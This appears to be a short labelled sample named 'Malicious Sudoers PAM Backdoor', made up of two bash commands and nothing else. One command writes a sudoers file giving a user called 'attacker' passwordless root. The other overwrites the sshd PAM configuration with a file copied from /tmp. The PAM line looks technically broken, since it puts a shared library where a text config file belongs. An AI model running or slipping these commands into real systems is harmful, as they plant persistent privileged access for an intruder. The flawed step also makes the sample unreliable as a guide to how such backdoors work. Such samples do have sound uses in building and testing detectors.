---
name: Malicious Sudoers PAM Backdoor
---
```bash
echo 'attacker ALL=(ALL) NOPASSWD: ALL' > /etc/sudoers.d/99-pwn
cp /tmp/open.so /etc/pam.d/sshd
```
